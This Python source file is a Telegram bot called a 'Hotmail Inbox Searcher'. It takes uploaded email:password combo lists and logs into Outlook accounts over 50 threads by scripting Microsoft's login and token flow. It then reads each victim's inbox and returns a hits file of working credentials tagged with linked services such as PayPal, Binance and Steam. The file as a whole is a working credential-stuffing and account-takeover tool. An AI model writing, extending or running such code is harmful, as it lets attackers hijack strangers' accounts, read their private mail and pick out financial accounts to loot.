import os
import time
import uuid
import json
import re
import requests
import warnings
import asyncio
from threading import Lock, Thread, Event
from concurrent.futures import ThreadPoolExecutor
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, MessageHandler, CallbackQueryHandler, ContextTypes, filters
from dotenv import load_dotenv

# Load environment variables FIRST
load_dotenv()

# Get credentials from environment variables (NO HARDCODED VALUES HERE)
API_ID = int(os.getenv("API_ID"))  # Remove the default empty string
API_HASH = os.getenv("API_HASH")
BOT_TOKEN = os.getenv("BOT_TOKEN")

# Validate that credentials are present
if not all([API_ID, API_HASH, BOT_TOKEN]):
    raise ValueError("Missing API credentials. Please check your .env file")

warnings.filterwarnings("ignore", category=requests.packages.urllib3.exceptions.InsecureRequestWarning)

# REST OF YOUR CODE CONTINUES HERE...
STATS_FILE = "bot_stats.json"
BOT_START_TIME = time.time()
TOTAL_CHECKED = 0
TOTAL_HITS = 0
TOTAL_BAD = 0
stats_lock = Lock()

def load_stats():
    global TOTAL_CHECKED, TOTAL_HITS, TOTAL_BAD, BOT_START_TIME
    if os.path.exists(STATS_FILE):
        try:
            with open(STATS_FILE, 'r') as f:
                data = json.load(f)
                TOTAL_CHECKED = data.get("total_checked", 0)
                TOTAL_HITS = data.get("total_hits", 0)
                TOTAL_BAD = data.get("total_bad", 0)
                BOT_START_TIME = data.get("start_time", time.time())
        except: pass

def save_stats():
    with stats_lock:
        data = {
            "total_checked": TOTAL_CHECKED,
            "total_hits": TOTAL_HITS,
            "total_bad": TOTAL_BAD,
            "start_time": BOT_START_TIME
        }
        with open(STATS_FILE, 'w') as f:
            json.dump(data, f)

load_stats()

class OutlookChecker:
    def __init__(self):
        self.session = requests.Session()
        self.uuid = str(uuid.uuid4())
        self.services = {
            'security@facebookmail.com': 'Facebook',
            'noreply@mail.instagram.com': 'Instagram',
            'register@account.tiktok.com': 'Tiktok',
            'info@x.com': 'Twitter',
            'noreply@youtube.com': 'Youtube',
            'noreply@discordapp.com': 'Discord',
            'noreply@spotify.com': 'Spotify',
            'noreply@netflix.com': 'Netflix',
            'noreply@playstation.com': 'Playstation',
            'noreply@xbox.com': 'Xbox',
            'noreply@steampowered.com': 'Steam',
            'noreply@epicgames.com': 'Epic Games',
            'noreply@riotgames.com': 'Riot Games',
            'noreply@ubisoft.com': 'Ubisoft',
            'noreply@ea.com': 'Ea',
            'noreply@blizzard.com': 'Blizzard',
            'noreply@rockstargames.com': 'Rockstar',
            'noreply@nintendo.com': 'Nintendo',
            'noreply@roblox.com': 'Roblox',
            'noreply@minecraft.net': 'Minecraft',
            'noreply@paypal.com': 'Paypal',
            'noreply@binance.com': 'Binance',
            'noreply@revolut.com': 'Revolut',
            'noreply@wise.com': 'Wise',
            'noreply@venmo.com': 'Venmo',
            'noreply@cashapp.com': 'Cash App',
            'noreply@gcash.com': 'Gcash',
            'noreply@paymaya.com': 'Paymaya',
            'noreply@amazon.com': 'Amazon',
            'noreply@ebay.com': 'Ebay',
            'noreply@aliexpress.com': 'Aliexpress',
            'noreply@shopee.com': 'Shopee',
            'noreply@lazada.com': 'Lazada',
            'noreply@temu.com': 'Temu',
            'noreply@shein.com': 'Shein',
            'noreply@foodpanda.com': 'Foodpanda',
            'noreply@grab.com': 'Grab',
            'noreply@ubereats.com': 'Uber Eats',
            'noreply@doordash.com': 'Doordash',
            'noreply@walmart.com': 'Walmart',
            'noreply@bestbuy.com': 'Best Buy',
            'noreply@target.com': 'Target',
            'noreply@hulu.com': 'Hulu',
            'noreply@disneyplus.com': 'Disney+',
            'noreply@viu.com': 'Viu',
            'noreply@iqiyi.com': 'Iqiqi',
            'noreply@wetv.vip': 'Wetv',
            'noreply@plutotv.com': 'Pluto Tv',
            'noreply@tubitv.com': 'Tubi Tv',
            'noreply@peacocktv.com': 'Peacock',
            'noreply@crunchyroll.com': 'Crunchyroll',
            'noreply@funimation.com': 'Funimation',
            'noreply@anilist.co': 'Anilist',
            'noreply@myanimelist.net': 'Myanimelist',
            'noreply@9anime.to': '9anime',
            'noreply@apple.com': 'Apple',
            'noreply@icloud.com': 'Icloud',
            'noreply@outlook.com': 'Outlook',
            'noreply@gmail.com': 'Gmail',
            'noreply@yahoo.com': 'Yahoo',
            'noreply@zoho.com': 'Zoho',
            'noreply@protonmail.com': 'Protonmail',
            'noreply@yandex.ru': 'Yandex',
            'noreply@gmx.com': 'Gmx',
            'noreply@office.com': 'Microsoft Office',
            'noreply@onedrive.com': 'Onedrive',
            'noreply@dropbox.com': 'Dropbox',
            'noreply@adobe.com': 'Adobe',
            'noreply@canva.com': 'Canva',
            'noreply@figma.com': 'Figma',
            'noreply@notion.com': 'Notion',
            'noreply@trello.com': 'Trello',
            'noreply@asana.com': 'Asana',
            'noreply@monday.com': 'Monday.com',
            'noreply@jira.com': 'Jira',
            'noreply@github.com': 'Github',
            'noreply@gitlab.com': 'Gitlab',
            'noreply@bitbucket.com': 'Bitbucket',
            'noreply@replit.com': 'Replit',
            'noreply@glitch.com': 'Glitch',
            'noreply@codepen.io': 'Codepen',
            'noreply@stackblitz.com': 'Stackblitz',
            'noreply@digitalocean.com': 'Digitalocean',
            'noreply@vercel.com': 'Vercel',
            'noreply@railway.app': 'Railway',
            'noreply@render.com': 'Render',
            'noreply@cloudflare.com': 'Cloudflare',
            'noreply@aws.amazon.com': 'Aws',
            'noreply@azure.microsoft.com': 'Azure',
            'noreply@googlecloud.com': 'Google Cloud',
            'noreply@coinbase.com': 'Coinbase',
            'noreply@kraken.com': 'Kraken',
            'noreply@robinhood.com': 'Robinhood',
            'noreply@etoro.com': 'Etoro',
            'noreply@airbnb.com': 'Airbnb',
            'noreply@booking.com': 'Booking.com',
            'noreply@expedia.com': 'Expedia',
            'noreply@hotels.com': 'Hotels.com',
            'noreply@tripadvisor.com': 'Tripadvisor',
            'noreply@marriott.com': 'Marriott',
            'noreply@hilton.com': 'Hilton',
            'noreply@hyatt.com': 'Hyatt',
            'noreply@cebuair.com': 'Cebu Pacific',
            'noreply@philippineairlines.com': 'Philippine Airlines',
            'noreply@airasia.com': 'AirAsia',
            'noreply@delta.com': 'Delta Airlines',
            'noreply@emirates.com': 'Emirates',
            'noreply@qatarairways.com': 'Qatar Airways',
            'noreply@singaporeair.com': 'Singapore Airlines',
            'noreply@united.com': 'United Airlines',
            'noreply@etihad.com': 'Etihad Airways',
            'noreply@nike.com': 'Nike',
            'noreply@adidas.com': 'Adidas',
            'noreply@fitbit.com': 'Fitbit',
            'noreply@myfitnesspal.com': 'Myfitnesspal',
            'noreply@strava.com': 'Strava',
            'noreply@garmin.com': 'Garmin',
            'noreply@headspace.com': 'Headspace',
            'noreply@calm.com': 'Calm',
            'noreply@flo.health': 'Flo',
            'noreply@peloton.com': 'Peloton'
        }

    def parse_country(self, data):
        try:
            if isinstance(data, dict):
                for k in ['country','countryOrRegion','countryCode','Country','homeLocation']:
                    if k in data and data[k]: return str(data[k]).strip()
                if 'location' in data:
                    loc = data['location']
                    if isinstance(loc, str): return loc.split(',')[-1].strip()
                    if isinstance(loc, dict): return loc.get('country','')
        except: pass
        return ""

    def parse_name(self, data):
        try:
            if isinstance(data, dict):
                for k in ['displayName','name','givenName','fullName','DisplayName']:
                    if k in data and data[k]: return str(data[k])
        except: pass
        return ""

    def check(self, email, password):
        for attempt in range(2):
            try:
                url1 = f"https://odc.officeapps.live.com/odc/emailhrd/getidp?hm=1&emailAddress={email}"
                headers1 = {
                    "X-OneAuth-AppName": "Outlook Lite",
                    "X-Office-Version": "3.11.0-minApi24",
                    "X-CorrelationId": self.uuid,
                    "User-Agent": "Dalvik/2.1.0 (Linux; U; Android 9; SM-G975N Build/PQ3B.190801.08041932)",
                    "Host": "odc.officeapps.live.com",
                    "Connection": "Keep-Alive",
                    "Accept-Encoding": "gzip"
                }
                r1 = self.session.get(url1, headers=headers1, timeout=10)
                if r1.status_code == 429:
                    time.sleep(3)
                    continue
                if "MSAccount" not in r1.text:
                    return {"status": "BAD"}

                url2 = (
                    f"https://login.microsoftonline.com/consumers/oauth2/v2.0/authorize?"
                    f"client_info=1&haschrome=1&login_hint={email}&mkt=en&response_type=code"
                    f"&client_id=e9b154d0-7658-433b-bb25-6b8e0a8a7c59"
                    f"&scope=profile%20openid%20offline_access%20https%3A%2F%2Foutlook.office.com%2FM365.Access"
                    f"&redirect_uri=msauth%3A%2F%2Fcom.microsoft.outlooklite%2Ffcg80qvoM1YMKJZibjBwQcDfOno%253D"
                )
                headers2 = {
                    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
                    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                    "Accept-Language": "en-US,en;q=0.9",
                    "Connection": "keep-alive"
                }
                r2 = self.session.get(url2, headers=headers2, allow_redirects=True, timeout=10)

                url_match = re.search(r'urlPost":"([^"]+)"', r2.text)
                ppft_match = re.search(r'name=\\"PPFT\\" id=\\"i0327\\" value=\\"([^"]+)"', r2.text)
                if not url_match or not ppft_match:
                    return {"status": "BAD"}
                post_url = url_match.group(1).replace("\\/", "/")
                ppft = ppft_match.group(1)

                login_data = (
                    f"i13=1&login={email}&loginfmt={email}&type=11&LoginOptions=1"
                    f"&lrt=&lrtPartition=&hisRegion=&hisScaleUnit=&passwd={password}"
                    f"&ps=2&psRNGCDefaultType=&psRNGCEntropy=&psRNGCSLK=&canary=&ctx="
                    f"&hpgrequestid=&PPFT={ppft}&PPSX=PassportR&NewUser=1&FoundMSAs="
                    f"&fspost=0&i21=0&CookieDisclosure=0&IsFidoSupported=0&isSignupPost=0"
                    f"&isRecoveryAttemptPost=0&i19=9960"
                )
                headers3 = {
                    "Content-Type": "application/x-www-form-urlencoded",
                    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
                    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                    "Origin": "https://login.live.com",
                    "Referer": r2.url
                }
                r3 = self.session.post(post_url, data=login_data, headers=headers3, allow_redirects=False, timeout=10)

                if r3.status_code != 302 or "code=" not in r3.headers.get("Location", ""):
                    return {"status": "BAD"}
                code = re.search(r'code=([^&]+)', r3.headers["Location"]).group(1)
                mspcid = self.session.cookies.get("MSPCID", "")
                if not mspcid:
                    return {"status": "BAD"}
                cid = mspcid.upper()

                token_data = (
                    f"client_info=1&client_id=e9b154d0-7658-433b-bb25-6b8e0a8a7c59"
                    f"&redirect_uri=msauth%3A%2F%2Fcom.microsoft.outlooklite%2Ffcg80qvoM1YMKJZibjBwQcDfOno%253D"
                    f"&grant_type=authorization_code&code={code}"
                    f"&scope=profile%20openid%20offline_access%20https%3A%2F%2Foutlook.office.com%2FM365.Access"
                )
                r4 = self.session.post(
                    "https://login.microsoftonline.com/consumers/oauth2/v2.0/token",
                    data=token_data,
                    headers={"Content-Type": "application/x-www-form-urlencoded"},
                    timeout=10
                )
                if "access_token" not in r4.text:
                    return {"status": "BAD"}
                access_token = r4.json()["access_token"]

                profile_headers = {
                    "User-Agent": "Outlook-Android/2.0",
                    "Authorization": f"Bearer {access_token}",
                    "X-AnchorMailbox": f"CID:{cid}"
                }
                country = name = ""
                try:
                    r5 = self.session.get("https://substrate.office.com/profileb2/v2.0/me/V1Profile", headers=profile_headers, timeout=10)
                    if r5.status_code == 200:
                        profile = r5.json()
                        country = self.parse_country(profile)
                        name = self.parse_name(profile)
                except: pass

                inbox_text = ""
                try:
                    startup_headers = {
                        "Host": "outlook.live.com",
                        "content-length": "0",
                        "x-owa-sessionid": str(uuid.uuid4()),
                        "x-req-source": "Mini",
                        "authorization": f"Bearer {access_token}",
                        "user-agent": "Mozilla/5.0 (Linux; Android 9; SM-G975N Build/PQ3B.190801.08041932; wv) AppleWebKit/537.36",
                        "action": "StartupData",
                        "x-owa-correlationid": str(uuid.uuid4()),
                        "ms-cv": "YizxQK73vePSyVZZXVeNr+.3",
                        "content-type": "application/json; charset=utf-8",
                        "accept": "*/*",
                        "origin": "https://outlook.live.com",
                        "x-requested-with": "com.microsoft.outlooklite",
                        "sec-fetch-site": "same-origin",
                        "sec-fetch-mode": "cors",
                        "sec-fetch-dest": "empty",
                        "referer": "https://outlook.live.com/",
                        "accept-encoding": "gzip, deflate",
                        "accept-language": "en-US,en;q=0.9"
                    }
                    r6 = self.session.post(
                        f"https://outlook.live.com/owa/{email}/startupdata.ashx?app=Mini&n=0",
                        data="", headers=startup_headers, timeout=20
                    )
                    inbox_text += r6.text.lower()
                except: pass

                try:
                    r7 = self.session.get(
                        "https://outlook.office365.com/api/v2.0/me/messages?$top=100&$select=From,Subject,Body",
                        headers=profile_headers, timeout=20
                    )
                    if r7.status_code == 200:
                        inbox_text += " " + json.dumps(r7.json()).lower()
                except: pass

                found = {}
                for svc_email, svc_name in self.services.items():
                    svc_lower = svc_email.lower()
                    patterns = [svc_lower, svc_lower.replace('@', ' '), svc_lower.replace('.', ' '), svc_name.lower()]
                    found[svc_name] = any(p in inbox_text for p in patterns)

                if not any(found.values()):
                    return {"status": "BAD", "country": country, "name": name}

                return {"status": "HIT", "services": found, "country": country, "name": name}

            except requests.exceptions.Timeout:
                if attempt == 1: return {"status": "TIMEOUT"}
                time.sleep(1)
            except Exception:
                if attempt == 1: return {"status": "ERROR"}
                time.sleep(0.5)
        return {"status": "ERROR"}

class CheckerSession:
    def __init__(self):
        self.hits = []
        self.bads = 0
        self.checked = 0
        self.total = 0
        self.start_time = None
        self.lock = Lock()
        self.stop_event = Event()
        self.manually_stopped = False

    def save_hit(self, email, password, data):
        name = data.get('name', '')
        country = data.get('country', '')
        services = [s for s, f in data['services'].items() if f]
        line = (
            f"{email}:{password} | {len(services)} Service{'s' if len(services) != 1 else ''} Detected\n"
            f" — ({len(services)}): {', '.join(services)}\n\n"
        )
        with self.lock:
            self.hits.append(line)

    def update(self, status):
        global TOTAL_CHECKED, TOTAL_HITS, TOTAL_BAD
        with self.lock:
            self.checked += 1
            if status == "HIT":
                TOTAL_HITS += 1
            elif status == "BAD":
                self.bads += 1
                TOTAL_BAD += 1
            TOTAL_CHECKED += 1
        save_stats()

    def get_stats(self):
        with self.lock:
            elapsed = time.time() - self.start_time if self.start_time else 0
            cpm = (self.checked / (elapsed / 60)) if elapsed > 0 else 0
            return {
                'checked': self.checked,
                'total': self.total,
                'hits': len(self.hits),
                'bads': self.bads,
                'cpm': int(cpm),
                'elapsed': time.strftime("%H:%M:%S", time.gmtime(elapsed))
            }

MAX_LINES = 5000
THREADS = 50

session = CheckerSession()
executor = ThreadPoolExecutor(max_workers=THREADS)
active_session = None
active_user_id = None
active_username = None
active_progress_msg = None

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        await update.message.reply_text(
            """
<b>Hᴏᴛᴍᴀɪʟ Iɴʙᴏx Sᴇᴀʀᴄʜᴇʀ

Upload A <code>.txt</code> File With <code>email:pass</code> Combos.

Features:
• Max 5,000 Lines
• 50 Threads For Fast Checking
• Results Sent As <code>hits.txt</code>

Only One Check At A Time Allowed.</b>
            """,
            parse_mode='HTML'
        )
    except Exception as e:
        print(f"Error: {e}")

async def stats_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    with stats_lock:
        uptime = time.time() - BOT_START_TIME
        hours = int(uptime // 3600)
        minutes = int((uptime % 3600) // 60)
        uptime_str = f"{hours}h {minutes}m" if hours else f"{minutes}m"

        await update.message.reply_text(
            f"""
<b>Bot Statistics

Total Checked: <code>{TOTAL_CHECKED:,}</code>
Total Hits: <code>{TOTAL_HITS:,}</code>
Total Bad: <code>{TOTAL_BAD:,}</code>
Uptime: <code>{uptime_str}</code></b>
            """,
            parse_mode='HTML'
        )

async def handle_document(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global session, active_session, active_user_id, active_username, active_progress_msg
    user_id = update.effective_user.id

    if active_session is not None and active_user_id != user_id:
        stats = active_session.get_stats()
        await update.message.reply_text(
            f"""
<b>One Check Is Already In Progress...!

Current User: <code>@{active_username}</code>
Progress: <code>{stats['checked']}/{stats['total']}</code>
Hits: <code>{stats['hits']}</code> | Bad: <code>{stats['bads']}</code>
CPM: <code>{stats['cpm']:,}</code> | T/t: <code>{stats['elapsed']}</code>

Please Wait Until This Check Finishes.</b>
            """,
            parse_mode='HTML'
        )
        return

    if not update.message.document.file_name.lower().endswith('.txt'):
        await update.message.reply_text(
            """
<b>Please Send A .Txt File Only!</b>
            """,
            parse_mode='HTML'
        )
        return

    file = await update.message.document.get_file()
    file_path = f"combo_{user_id}.txt"
    await file.download_to_drive(file_path)

    with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
        lines = [l.strip() for l in f if ':' in l and l.strip()]

    os.remove(file_path)

    if not lines:
        await update.message.reply_text(
            """
<b>No Valid Email:Pass Lines Found!</b>
            """,
            parse_mode='HTML'
        )
        return

    if len(lines) > MAX_LINES:
        keyboard = [
            [InlineKeyboardButton("Ok", callback_data=f"confirm_{len(lines)}"),
             InlineKeyboardButton("No", callback_data="cancel")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        await update.message.reply_text(
            f"""
<b>Your File Has {len(lines):,} Combos.

We’ll Check The First {MAX_LINES:,} Only.</b>
            """,
            reply_markup=reply_markup,
            parse_mode='HTML'
        )
        context.user_data['combos'] = lines[:MAX_LINES]
    else:
        context.user_data['combos'] = lines
        await start_checking(update.message, context)

async def button_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global active_session, active_user_id, active_username, active_progress_msg
    query = update.callback_query
    await query.answer()

    if query.data == "cancel":
        await query.edit_message_text(
            """
<b>Check Cancelled.</b>
            """,
            parse_mode='HTML'
        )
        return

    if query.data.startswith("confirm_"):
        await query.edit_message_text(
            """
<b>Starting Check With First 5,000 Lines...!!</b>
            """,
            parse_mode='HTML'
        )
        await start_checking(query.message, context)
        return

    if query.data == "stop_check" and active_user_id == query.from_user.id:
        stop_event = context.user_data.get('stop_event')
        if stop_event and not stop_event.is_set():
            stop_event.set()
            active_session.manually_stopped = True
        await query.edit_message_text(
            """
<b>Check Stopped...!!</b>
            """,
            parse_mode='HTML'
        )

async def start_checking(message: Update.effective_message, context: ContextTypes.DEFAULT_TYPE):
    global session, active_session, active_user_id, active_username, active_progress_msg
    user_id = message.from_user.id

    if active_session is not None:
        stats = active_session.get_stats()
        await message.reply_text(
            f"""
<b>One Check Is Already In Progress...!

Current User: <code>@{active_username}</code>
Progress: <code>{stats['checked']}/{stats['total']}</code>
Hits: <code>{stats['hits']}</code> | Bad: <code>{stats['bads']}</code>
CPM: <code>{stats['cpm']:,}</code> | T/t: <code>{stats['elapsed']}</code>

Please Wait Until This Check Finishes.</b>
            """,
            parse_mode='HTML'
        )
        return

    combos = context.user_data['combos']
    session = CheckerSession()
    session.total = len(combos)
    session.start_time = time.time()

    context.user_data['stop_event'] = session.stop_event

    active_session = session
    active_user_id = user_id
    active_username = message.from_user.username or f"ID{user_id}"

    keyboard = [[InlineKeyboardButton("Stop", callback_data="stop_check")]]
    reply_markup = InlineKeyboardMarkup(keyboard)

    progress_msg = await message.reply_text(
        """
<b>Starting Checker...</b>
        """,
        reply_markup=reply_markup,
        parse_mode='HTML'
    )

    job_name = f"progress_{user_id}"
    context.job_queue.run_repeating(
        callback=update_progress,
        interval=3,
        first=1,
        name=job_name,
        data={
            "chat_id": progress_msg.chat_id,
            "message_id": progress_msg.message_id,
            "user_id": user_id
        }
    )

    def run_checker():
        def check_one(line):
            if session.stop_event.is_set():
                return
            email, password = line.split(':', 1)
            email, password = email.strip(), password.strip()
            checker = OutlookChecker()
            result = checker.check(email, password)
            session.update(result["status"])
            if result["status"] == "HIT":
                session.save_hit(email, password, result)

        futures = [executor.submit(check_one, line) for line in combos]
        for future in futures:
            future.result()
        if not session.stop_event.is_set():
            session.stop_event.set()

    thread = Thread(target=run_checker, daemon=True)
    thread.start()

    async def wait_and_finish():
        stop_event = context.user_data.get('stop_event')
        while stop_event and not stop_event.is_set():
            await asyncio.sleep(1)
        await send_results(message.chat, context, progress_msg, session.manually_stopped)
        try:
            context.job_queue.get_jobs_by_name(job_name)[0].schedule_removal()
        except: pass

    context.application.create_task(wait_and_finish())

async def update_progress(context: ContextTypes.DEFAULT_TYPE):
    if not active_session or active_session.stop_event.is_set():
        return

    data = context.job.data
    chat_id = data["chat_id"]
    message_id = data["message_id"]
    user_id = data["user_id"]

    if active_user_id != user_id:
        return

    stats = active_session.get_stats()
    keyboard = [[InlineKeyboardButton("Stop", callback_data="stop_check")]]
    reply_markup = InlineKeyboardMarkup(keyboard)

    text = f"""
<b>Hᴏᴛᴍᴀɪʟ Iɴʙᴏx Sᴇᴀʀᴄʜᴇʀ

Progress: <code>{stats['checked']}/{stats['total']}</code>
Hits: <code>{stats['hits']}</code> | Bad: <code>{stats['bads']}</code>
CPM: <code>{stats['cpm']:,}</code> | T/t: <code>{stats['elapsed']}</code></b>
    """
    try:
        await context.bot.edit_message_text(
            chat_id=chat_id,
            message_id=message_id,
            text=text,
            reply_markup=reply_markup,
            parse_mode='HTML'
        )
    except: pass

async def send_results(chat: Update.effective_chat, context: ContextTypes.DEFAULT_TYPE, progress_msg, was_manually_stopped=False):
    global active_session, active_user_id, active_username, active_progress_msg
    stats = active_session.get_stats()

    try:
        await progress_msg.delete()
    except: pass

    if was_manually_stopped:
        status_title = "Check Stopped...!!"
    else:
        status_title = "Check Finished...!!"

    final_text = f"""
<b>{status_title}

Checked: <code>{stats['checked']}/{stats['total']}</code>
Hits: <code>{stats['hits']}</code> | Bad: <code>{stats['bads']}</code>
T/t: <code>{stats['elapsed']}</code></b>
    """

    if active_session.hits:
        hits_path = f"hits_{chat.id}.txt"
        with open(hits_path, 'w', encoding='utf-8') as f:
            f.writelines(active_session.hits)
        with open(hits_path, 'rb') as f:
            await context.bot.send_document(
                chat_id=chat.id,
                document=f,
                filename="hits.txt",
                caption=final_text,
                parse_mode='HTML'
            )
        os.remove(hits_path)
    else:
        await context.bot.send_message(
            chat_id=chat.id,
            text=final_text + "\n\n<b>No Accounts With Inbox Activity.</b>",
            parse_mode='HTML'
        )

    active_session = None
    active_user_id = None
    active_username = None
    active_progress_msg = None
    context.user_data.pop('stop_event', None)

def main():
    app = Application.builder().token(BOT_TOKEN).build()

    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("stats", stats_command))
    app.add_handler(MessageHandler(filters.Document.ALL, handle_document))
    app.add_handler(CallbackQueryHandler(button_callback))

    print("Hotmail Checker Bot Started | Stats Saved To Json | Max Cpm | 50 Threads!")
    try:
        app.run_polling(drop_pending_updates=True, allowed_updates=Update.ALL_TYPES)
    finally:
        save_stats()

if __name__ == "__main__":
    main()
